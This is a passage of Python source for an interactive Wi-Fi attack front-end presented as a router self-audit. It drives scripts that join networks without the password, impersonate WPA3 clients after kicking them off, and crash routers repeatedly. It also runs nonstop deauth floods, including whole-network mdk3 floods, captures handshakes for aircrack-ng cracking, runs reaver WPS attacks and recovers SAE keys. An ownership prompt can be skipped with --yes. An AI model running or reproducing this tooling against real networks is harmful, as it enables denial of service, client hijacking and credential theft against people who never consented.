                if psk and sae: args += ['--mixed-mode']
                elif psk: args += ['--wpa2']
            elif script == '04_preauth_plaintext_data.py':
                args = wssid + ips
            elif script == '09_pmf_category_bit.py':
                args = wssid + ['--victim', v]
            elif script == '03_stale_sae_zero_pmk.py':
                sta = None
                if a.victim:
                    try: sta = d.mac(a.victim)
                    except ValueError:
                        results.append((band_tag, name, TAG_UNKNOWN, 'bad --victim address')); continue
                else:
                    cands = sae_candidates(sn, bssid)
                    if cands: sta = cands[0][0]          # most recently heard
                if sta is None:
                    results.append((band_tag, name, TAG_UNKNOWN,
                                    'no device logged into this network with WPA3 while the check was watching '
                                    '(on mixed WPA2/WPA3 networks phones often log in via WPA2) — from the menu, '
                                    'option 3 lets you pick any connected device, kick it off and try it yourself'))
                    continue
                if a.victim or time.time() - cands[0][1] < 15:
                    kick_and_wait(a, sn, bssid, sta, net)      # connected now: kick it off to make the login stale
                args = wssid + ['--sta', d.macs(sta)]
            elif script == '07_auth_frame_client_removal.py':
                args = ['--victim', v, '--alg', '1']
            elif script == '08_four_address_client_removal.py':
                args = wssid + ['--victim', v]
            elif script == '05_owe_null_deref_crash.py':
                args = wssid + ['--form', 'wpa2' if psk else 'wpa3', '--confirm-crash']
                crash_done.add(script)
            else:                                          # 06_msg4_null_deref_crash.py
                args = wssid + ['--confirm-crash']
                crash_done.add(script)
            print('\n--- TEST (%s): %s ---' % (band_tag, name))
            rc, out = run(script, args, common)
            verdict = plain_verdict(script, out)
            if verdict:
                tag = verdict[0]
                detail = 'see the WHAT THIS MEANS line above'
                if script == '03_stale_sae_zero_pmk.py' and tag == TAG_UNKNOWN:
                    detail = 'no reusable WPA3 login at test time — neither a pass nor a fail'
                results.append((band_tag, name, tag, detail))
                if script in ('05_owe_null_deref_crash.py', '06_msg4_null_deref_crash.py') and tag == TAG_PROBLEM:
                    wait_router_back(sn, bssid)
            else:
                results.append((band_tag, name, TAG_UNKNOWN, 'the test did not complete — see its output above'))

    # Return the radio to the first band's channel so the interactive menu keeps working on the
    # network it had selected (menu 13 re-enters the menu after the check).
    if len(targets) > 1 and targets[0][1].get('ch'):
        set_channel(a.iface, targets[0][1]['ch'], quiet=True)

    # The report: everything a normal user needs is on these lines.
    print('\n' + '=' * 72)
    print('REPORT — which problems does your router have?')
    print('=' * 72)
    for band_tag, name, tag, detail in results:
        print('  %-16s %-6s %s' % (tag, band_tag, name))
        if detail: print('                         %s' % detail)
    count = lambda t: sum(1 for _, _, x, _ in results if x == t)
    print('\nSummary: %d problem(s) found, %d attack(s) resisted, %d could not be tested, %d skipped.'
          % (count(TAG_PROBLEM), count(TAG_SAFE), count(TAG_UNKNOWN), count(TAG_SKIP)))
    if count(TAG_PROBLEM):
        print('\n  "Problem found" means: anyone nearby could do what the script just did, without the\n'
              '  password. The bug is in the router itself — install the newest firmware, and if no\n'
              '  update fixes it, replace the router. Changing the Wi-Fi password does NOT help.')
    if count(TAG_UNKNOWN):
        print('\n  "Could not be tested" is not a pass: re-run this check while a phone is connected (and,\n'
              '  for the WPA3 tests, while it logs in with WPA3 showing in the phone\'s Wi-Fi details).')
    if count(TAG_SKIP):
        print('\n  Skipped tests can be included: the crash tests with --yes-reboot, the WPA2/WPA3 ones\n'
              '  by running the check against a network with that security type.')
    print('\n  Not part of this check: option 10 (recover the WPA3 secret key from a captured login) —\n'
          '  it needs a real login captured on demand, so run it from the menu while a device connects.')


def main():
    # Wrap the whole front-end so Ctrl-C exits cleanly with one line and no traceback.
    # The two places the user is most likely to hit Ctrl-C are the input() prompts (handled in ask())
    # and the long time.sleep() calls in the WPA3-login / silent-client waits.
    try:
        _main()
    except KeyboardInterrupt:
        print('\nInterrupted.')
        sys.exit(130)


def _main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--iface'); ap.add_argument('--mon-iface', help='force this interface for monitoring (keeps others connected)')
    ap.add_argument('--inject', default=os.path.join(HERE, 'inject'))
    ap.add_argument('--tcpdump', default=os.environ.get('TCPDUMP', 'tcpdump'))
    ap.add_argument('--scan-time', type=float, default=4.0,
                    help='seconds to listen for beacons before offering the network list (default %(default)s)')
    ap.add_argument('--scan-only', action='store_true', help='list the networks heard and exit (transmits nothing)')
    ap.add_argument('--offline', action='store_true',
                    help='passive offline proofs on a recorded capture: no monitor interface, no scanning, no transmissions')
    # Address auto-selection. The interactive picker stays the default; these flags let the user
    # skip prompts for scripted / repeat runs against a known AP and client.
    ap.add_argument('--bssid', help='use this AP BSSID directly; skip the network picker')
    ap.add_argument('--ssid', help='only consider networks with this SSID; auto-pick if exactly one matches')
    ap.add_argument('--victim', help='MAC of the target client: impersonated by proof 03, removed by proofs 07/08/09')
    ap.add_argument('--lan-ips', metavar='"UNUSED_IP GATEWAY_IP"',
                    help='override the auto-detected LAN IPs for the ARP proofs (e.g. "192.168.8.214 192.168.8.1")')
    ap.add_argument('--yes', action='store_true',
                    help='skip the "Do you own this AP?" safety question (for scripted use)')
    ap.add_argument('--no-install', action='store_true',
                    help='do not install missing system tools (tcpdump, iw, ip, gcc, make) automatically;\n'
                         'print the command to install them by hand instead. Default: they are installed\n'
                         'with the distribution\'s own package manager after one yes/no question\n'
                         '(auto-answered yes together with --yes)')
    ap.add_argument('--yes-reboot', action='store_true',
                    help='skip the REBOOT confirmation for the crash proofs (05/06) and include the crash\n'
                         'tests in --audit without asking')
    ap.add_argument('--auto', action='store_true',
                    help='pick the strongest network and the most recently active client without prompting')
    ap.add_argument('--band', choices=('2.4', '5'),
                    help='only consider networks on this band (2.4 GHz channels 1-13 or 5 GHz channels 36-165).\n'
                         'The automatic full check otherwise runs on BOTH bands of a dual-band router')
    ap.add_argument('--dry-run', action='store_true',
                    help='preview mode: every proof runs without transmitting anything (no deauths, no test frames)')
    ap.add_argument('--technical', action='store_true',
                    help='start with technical (security-researcher) menu labels instead of plain English')
    ap.add_argument('--audit', action='store_true',
                    help='automatic full check: after picking the network, run every applicable test with\n'
                         'no further questions and print a plain-English report of which problems the\n'
                         'router has. Combine with --yes --auto (and --bssid/--ssid/--victim as needed)\n'
                         'for a zero-question run; add --yes-reboot to include the two crash tests')
    ap.add_argument('--attack-time', metavar='T',
                    help='duration of the stoppable attacks — the option-14 deauth, the option-15\n'
                         'mdk3 flood, the option-17 WPS attack AND the crash-router proofs (menu 4/5);\n'
                         'skips their prompt: plain seconds or with a unit — 30, 30s, 2m, 1h — or "inf" for\n'
                         'nonstop. Default: the attacks ask, and Enter there means nonstop (infinite)\n'
                         'until Ctrl-C')
    ap.add_argument('--wordlist', metavar='FILE',
                    help='wordlist for option 16\'s offline password check (aircrack-ng). Default:\n'
                         'Kali\'s rockyou.txt is used when present, otherwise the path is asked for;\n'
                         'a .gz is unpacked automatically')
    a = ap.parse_args()
    # Attack durations (--attack-time: deauth and crash attacks), pre-parsed so a bad value dies
    # at startup, not mid-attack.
    if a.attack_time is None: a.attack_secs = 'ask'
    else:
        try: a.attack_secs = parse_attack_duration(a.attack_time)
        except ValueError as e: sys.exit('--attack-time: %s' % e)
    print(__doc__)
    ensure_dependencies(a)   # installs any missing system tool with the distro's own package manager
    if a.offline:
        if not a.yes:
            if ask('Do you own this access point or have written permission to test it? (yes/no)') != 'yes': sys.exit('stopping')
        while True:
            k = choose('Offline proofs (passive; nothing is transmitted):', [
                'recover the SAE session key from a passive capture (state search)',
                'quit'])
            if k == 1: break
            cap = ask('path of a capture with one complete WPA3 login')
            if not cap: continue
            if not os.path.isfile(cap): print('not a file: %s' % cap); continue
            b = a.bssid or ask('BSSID of the AP in the capture (Enter to detect it)')
            run('sae_state_search.py', ['--pcap', cap] + (['--bssid', b] if b else []), [])
        return
    if not a.scan_only:
        if not a.yes:
            if ask('Do you own this access point or have written permission to test it? (yes/no)') != 'yes': sys.exit('stopping')
        a.inject = ensure_injector(a.inject)
    if not (shutil.which(a.tcpdump) or os.path.exists(a.tcpdump)): sys.exit('tcpdump not found')
    # Capture the default gateway and interface IPs BEFORE any interface manipulation — putting
    # an interface into monitor mode disconnects it and wipes the default route, so reading it
    # later would fail (common cause of wrong/hardcoded IPs in the ARP proofs).
    capture_network_state()
    if _CACHED_NET['gw']:
        print('Default gateway: %s (captured before monitor-mode switch)' % _CACHED_NET['gw'])
    # Find a wireless interface and make sure it is in monitor mode. If none is in monitor mode
    # yet, this auto-converts one (tell NetworkManager to leave it alone, then switch to monitor).
    ensure_monitor_iface(a)
    print('\nInterface %s.' % a.iface)
    # 5 GHz support check: drop the 5 GHz channels from sweeps when the adapter has no 5 GHz radio
    # (dwelling on them would waste ~15 s on channels the hardware cannot receive).
    _set_supported_channels(a.iface)
    if a.scan_time <= 0: sys.exit('--scan-time must be positive')
    sn = Sniffer(a.tcpdump, a.iface)
    start_air_guard(a.iface, sn)   # watchdog: adapter back into monitor mode + capture restarted on failure
    try:
        # Outer loop: network selection. Re-entered when the user picks "switch router" (option 12)
        # in the proof menu — the sniffer's network list is cleared and the channels re-swept.
        while True:
            with sn.lock: sn.nets.clear()       # forget previous scan when switching routers
            nets = find_beacons(sn, a.iface, a.scan_time)
            if not nets:
                # Sweep found nothing on any channel. Diagnose before giving up.
                print('\nNo beacons heard on any channel.')
                diagnose_no_beacons(a.iface)
                if ask('Retune the interface and press Enter to scan again (q to quit)') == 'q': sys.exit()
                nets = find_beacons(sn, a.iface, a.scan_time)
                if not nets:
                    print('\nNo beacons heard on any channel.')
                    diagnose_no_beacons(a.iface)
                    sys.exit('still nothing after re-scanning')
            picked = pick_net(nets, a)
            # Picker loop: 's' / 'a' from the network list extend the scan instead of taking the
            # first networks heard — 'more' listens 10 s longer, 'sweep' tunes through every
            # supported channel. Networks accumulate in sn.nets across both.
            while picked in ('more', 'sweep'):
                if picked == 'more':
                    print('\nListening 10 more seconds on the current channel ...')
                    time.sleep(10)
                    if sn.dead and not recover_capture('listening longer'): sys.exit('capture died while listening.')
                else:
                    nets = sweep_channels(sn, a.iface, nets,
                                          skip=(iw_info(a.iface) or {}).get('channel'))
                with sn.lock: nets = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
                print('%d network(s) heard in total.' % len(nets))
                picked = pick_net(nets, a)
            if picked is None: return            # --scan-only printed the list
            bssid, net, ssid = picked
            # If the selected network's beacon says it is on a different channel than the interface
            # is now (common after the sweep), switch to it automatically.
            if net.get('ch'):
                info = iw_info(a.iface) or {}
                if info.get('channel') != net['ch']:
                    print('\nSelected network is on channel %d; switching the interface to match.' % net['ch'])
                    set_channel(a.iface, net['ch'])
                    time.sleep(1)            # let a beacon on the right channel arrive
            common = ['--iface', a.iface, '--bssid', d.macs(bssid), '--inject', a.inject, '--tcpdump', a.tcpdump]
            if net.get('ch'): common += ['--channel', str(net['ch'])]   # crash loop drift guard
            if a.technical: common.append('--technical')   # proofs then also print the router-side shell check
            if a.dry_run: common.append('--dry-run')        # preview: the proofs transmit nothing
            wssid = ['--ssid', ssid]
            psk, sae = 2 in net['akms'] or 6 in net['akms'], 8 in net['akms']
            if a.audit:
                # Automatic full check straight after network selection (--audit): every
                # applicable test, on every band of this router that was heard, no further
                # questions, then the report, then exit.
                targets = router_bands(bssid, net, ssid, nets, band=a.band)
                announce_bands(targets)
                run_audit(a, sn, targets, audit_crash_flag(a))
                return
            menu_ok = [
                (True, ''),
                (psk or sae, 'needs WPA2 or WPA3'),
                (sae, 'needs WPA3'),
                (psk, 'needs WPA2'),
                (psk or sae, ''),
                (psk, 'needs WPA2'),
                (True, ''),
                (True, ''),
                (True, ''),
                (sae, 'needs WPA3'),
            ]
            # Inner loop: proof menu. Option 12 breaks out to the outer loop (switch router).
            while True:
                labels = MENU_LABELS[a.technical]
                mode_name = 'technical' if a.technical else 'simple'
                other_name = 'simple' if a.technical else 'technical'
                print('\nSelected: %s "%s" — signal %s (%s)' % (d.macs(bssid), ssid, fmt_sig(net.get('sig')), sec(net)))
                for i in range(10):
                    ok, why = menu_ok[i]
                    tag = '' if ok else '   [N/A: %s]' % why
                    print('  %2d  %s%s' % (i + 1, labels[i], tag))
                print('  11  quit')
                print('  12  pick a different router (re-scan)')
                print('  13  automatic full check — run every test and give me a report')
                print('  14  kick a device off and KEEP it off (deauth: nonstop until Ctrl-C, or a time you set)')
                mdk_here = find_mdk()[0]      # re-checked every redraw: option 15 may install it mid-session
                print('  15  deauth flood with the classic mdk3 tool — one device or the WHOLE network%s'
                      % ('' if mdk_here else '   [mdk3/mdk4 not installed yet — picking this installs it]'))
                print('  16  capture the login handshake — record a device\'s WPA/WPA2 login, then try the password offline%s'
                      % ('' if psk else '   [N/A: needs WPA/WPA2 — WPA3 logins resist offline attacks; use option 10]'))
                print('  17  WPS attack with reaver — PixieDust or PIN guessing%s'
                      % ('' if net.get('wps') else '   [N/A: this network shows no WPS]'))
                print('  18  watch the signal strength live — this router (*) and every neighbour, every second')
                print('   t  switch to %s view (currently: %s)' % (other_name, mode_name))
                s = ask('number').strip().lower()
                if s == 't':
                    a.technical = not a.technical
                    print('\nSwitched to %s view.' % ('technical' if a.technical else 'simple'))
                    # keep the --technical flag handed to the proofs in sync with the menu view
                    if '--technical' in common: common.remove('--technical')
                    else: common.append('--technical')
                    continue
                if s in ('q', 'quit', '11'): sys.exit()
                if s in ('12', 'r'): break        # back to the network picker
                if s == '13':
                    # Automatic full check on the selected network and every other band of the
                    # same router: everything runs with no further questions and ends with the
                    # plain-English report.
                    targets = router_bands(bssid, net, ssid, nets, band=a.band)
                    announce_bands(targets)
                    run_audit(a, sn, targets, audit_crash_flag(a))
                    continue
                if s == '14':
                    # Continuous deauth attack on one chosen device: infinite by default (until
                    # Ctrl-C), or the custom time entered at its prompt / given with --attack-time.
                    menu_deauth_attack(a, sn, bssid, net, ssid)
                    continue
                if s == '15':
                    # The same attack shape, but driven by the classic standalone mdk3/mdk4 — and
                    # with a whole-network mode option 14 does not have. mdk3 is looked up and
                    # installed here (first pick only); a failed install returns to this menu.
                    menu_mdk_attack(a, sn, bssid, net, ssid)
                    continue
                if s == '16':
                    # The handshake capture: kick (or wait), record the 4-way handshake, then the
                    # optional aircrack-ng password check. Only meaningful on WPA/WPA2 — a WPA3/SAE
                    # handshake key is derived per-login and cannot be dictionary-attacked offline.
                    if not psk:
                        print('\n  Option 16 is not available on this network: it needs WPA/WPA2 (a pre-shared\n'
                              '  key whose handshake can be attacked offline). This network is: %s.\n'
                              '  WPA3/SAE logins use a per-login key instead — option 10 recovers THAT key.\n'
                              '  (pick another option, or 12 to choose a different router)' % sec(net))
                        continue
                    menu_handshake_capture(a, sn, bssid, net, ssid)
                    continue
                if s == '17':
                    # The WPS attack: reaver/wash install themselves on demand. Gated on the
                    # beacon advertising WPS at all — nothing to attack otherwise.
                    if not net.get('wps'):
                        print('\n  Option 17 is not available on this network: its beacon carries no WPS\n'
                              '  element, so there is no WPS registrar to attack. This network is: %s.\n'
                              '  (pick another option, or 12 to choose a different router)' % sec(net))
                        continue
                    menu_wps_attack(a, sn, bssid, net, ssid)
                    continue
                if s == '18':
                    # Live signal view: dBm per network, refreshed in place — the adapter
                    # placement helper, watchdog-protected like every other screen.
                    menu_signal_watch(a, sn, bssid, net, ssid)
                    continue
                if not (s.isdigit() and 1 <= int(s) <= 10): continue
                k = int(s) - 1
                if not menu_ok[k][0]:
                    print('\n  Option %d is not available on this network: %s.\n  This network is: %s\n  (pick another option, or 12 to choose a different router)'
                          % (k + 1, menu_ok[k][1], sec(net)))
                    continue
                if k == 0:
                    if a.lan_ips:
                        ips = a.lan_ips.split()
                    else:
                        unused, gw = guess_lan_ips(sn)
                        ips = [unused, gw]
                    if not confirm('\n%s\n  The script tries to connect to the router without knowing the password.\n  It sends a special tag that tricks the router into skipping the password check.\n  After connecting, it sends 3 test messages and listens for the router\'s answer\n  automatically — you don\'t need to check anything on the router yourself.\n  LAN IPs auto-detected: %s / %s' % (MENU_LABELS[a.technical][0], ips[0], ips[1])): continue
                    run('01_wps_ie_assoc_bypass.py', wssid + ['--arp'] + ips, common)
                elif k == 1:
                    if a.lan_ips:
                        ips = a.lan_ips.split()
                    else:
                        unused, gw = guess_lan_ips(sn)
                        ips = [unused, gw]
                    mode = 'mixed-mode' if (psk and sae) else 'WPA2' if psk else 'WPA3-SAE'
                    if not confirm('\n%s\n  The script connects without the password, then gets full internet access:\n  it pings the router and gets an IP address (like a normal device would).\n  The connection stays open until you press Ctrl-C.\n  LAN IPs: %s / %s  |  mode: %s' % (MENU_LABELS[a.technical][1], ips[0], ips[1], mode)): continue
                    clock = ['--clock-timeout', '15', '--dhcp-hostname', DHCP_HOSTNAME, '--hold', 'inf']
                    if psk and sae: clock += ['--mixed-mode']
                    elif psk: clock += ['--wpa2']
                    run('02_zero_pmk_wps_path.py', wssid + ['--arp'] + ips + clock, common)
                elif k == 2:
                    # --victim lets scripted runs impersonate a specific device without any prompt.
                    if a.victim:
                        try: sta = d.mac(a.victim)
                        except ValueError: print('bad --victim address: %s' % a.victim); continue
                        caveat = ('\n  (a --victim address must be a device that logged into this WPA3 network earlier,\n'
                                  '  or the router will refuse it)')
                    else:
                        pick = pick_proof3_target(sn, bssid, net, ssid)
                        if pick is None:
                            continue                     # message already printed; back to the menu
                        if pick == 'wait':
                            print('Waiting for a WPA3 login (up to 2 min) — connect a device to "%s" now,\nor wait if you expect one to reconnect by itself (Ctrl-C to stop) ...' % ssid)
                            t0 = time.time(); sta = None
                            while time.time() - t0 < 120 and sta is None:
                                time.sleep(1)
                                if sn.dead and not recover_capture('the WPA3-login wait'):
                                    sys.exit('capture died during the WPA3-login wait.')
                                print('\r  waiting for a login ... %3d s left  ' % (119 - int(time.time() - t0)), end='', flush=True)
                                with sn.lock:
                                    c = [s for (b, s), t in sn.assoc_ok.items() if b == bssid and t > t0 and (bssid, s) in sn.sae]
                                if c: sta = c[-1]
                            print()
                            if sta is None:
                                print('No WPA3 login seen. Returning to the menu.'); continue
                            print('Login seen from %s.' % d.macs(sta))
                            caveat = ''
                        else:
                            sta = pick
                            with sn.lock: sae_seen = (bssid, sta) in sn.sae
                            caveat = ('' if sae_seen else
                                      '\n  NOTE: this device was NOT seen logging in with WPA3, so the router will most\n'
                                      '  likely refuse the connection — that is not a pass or a fail for the router.\n'
                                      '  The test only means something after the device logs in with WPA3 (check the\n'
                                      '  phone\'s Wi-Fi details say "WPA3"), or answer w at the picker to wait for one.')
                    if not confirm('\n%s\n  The script sends a kick-off (deauth) signal to the device, waits for it to leave,\n  then connects AS that device without the password.\n  The router thinks the script is the original device.\n  Target: %s\n  (the deauth happens automatically — you don\'t need to do anything)%s' % (
                            MENU_LABELS[a.technical][2], d.macs(sta), caveat)): continue
                    kick_and_wait(a, sn, bssid, sta, net)
                    print('Running the proof.')
                    run('03_stale_sae_zero_pmk.py', wssid + ['--sta', d.macs(sta)], common)
                    # Comparison AFTER the real test: a fake address that never logged in gets NO
                    # deauth (there is nothing to kick off) and is SUPPOSED to be refused — it only
                    # shows how the router treats a complete stranger.
                    print('\nFor comparison: the same request from a fake address that never logged in.\n  (no deauth in this step — a refusal here is normal and expected)')
                    run('03_stale_sae_zero_pmk.py', wssid + ['--sta', CONTROL_STA], common)
                elif k == 3:
                    if a.lan_ips:
                        ips = a.lan_ips.split()
                    else:
                        unused, gw = guess_lan_ips(sn)
                        ips = [unused, gw]
                    if not confirm('\n%s\n  The script connects without finishing the password check, then sends\n  messages to the router that should be rejected but might be accepted.\n  The answer is checked automatically (the script listens for the router\'s reply)\n  — no need to log into the router.\n  LAN IPs: %s / %s' % (MENU_LABELS[a.technical][3], ips[0], ips[1])): continue
                    run('04_preauth_plaintext_data.py', wssid + ips, common)
                elif k in (4, 5):
                    if not (a.yes_reboot or confirm('\n%s\n  WARNING: the router will reboot and everyone on it will be disconnected.\n  Like the option-14 deauth, the attack now runs until you stop it: the crash sequence\n  repeats until the router goes down — and again after every reboot — until you press\n  Ctrl-C or the time you enter runs out, and a banner tells you the moment it is down.\n  Only run this if you\'re okay with the router going down repeatedly.' % MENU_LABELS[a.technical][k])): continue
                    # Same time prompt as the option-14 deauth: Enter (the default) = nonstop /
                    # infinite until Ctrl-C; a custom time (30, 30s, 2m, 1h) ends it on its own.
                    duration = ask_attack_duration(a)
                    dargs = ['--confirm-crash', '--duration', 'inf' if duration is None else '%g' % duration]
                    # on_interrupt='return': Ctrl-C stops the attack and comes back here, to the
                    # menu, instead of exiting the whole tool.
                    if k == 4: run('05_owe_null_deref_crash.py', wssid + ['--form', 'wpa2' if psk else 'wpa3'] + dargs, common, on_interrupt='return')
                    else: run('06_msg4_null_deref_crash.py', wssid + dargs, common, on_interrupt='return')
                elif k == 9:
                    if not confirm('\n%s\n  The script listens for a device to log in, captures the login exchange,\n  then cracks the WPA3 secret key offline — no password needed.\n  Connect a device to "%s" with the correct password now. Waiting up to 2 min.' % (MENU_LABELS[a.technical][9], ssid)): continue
                    cap = capture_sae_login(a.tcpdump, a.iface, sn, bssid, ssid)
                    if cap: run('sae_state_search.py', ['--pcap', cap, '--bssid', d.macs(bssid)], [])
                    else: print('No SAE login captured. Returning to the menu.')
                else:
                    role = 'WPA3 client (stays connected)' if k == 8 else 'client to remove'
                    v = pick_victim(sn, bssid, a, role=role)
                    if not v:
                        print('No victim selected. Returning to the menu.'); continue
                    if not confirm('\n%s\n  Target: %s' % (MENU_LABELS[a.technical][k], v)): continue
                    if k == 6:
                        run('07_auth_frame_client_removal.py', ['--victim', v, '--alg', '1'], common)
                    elif k == 7: run('08_four_address_client_removal.py', wssid + ['--victim', v], common)
                    else: run('09_pmf_category_bit.py', wssid + ['--victim', v], common)
    finally:
        if _GUARD is not None: _GUARD.stop()   # no recovery race against the closing capture
        sn.close()


if __name__ == '__main__':
    main()
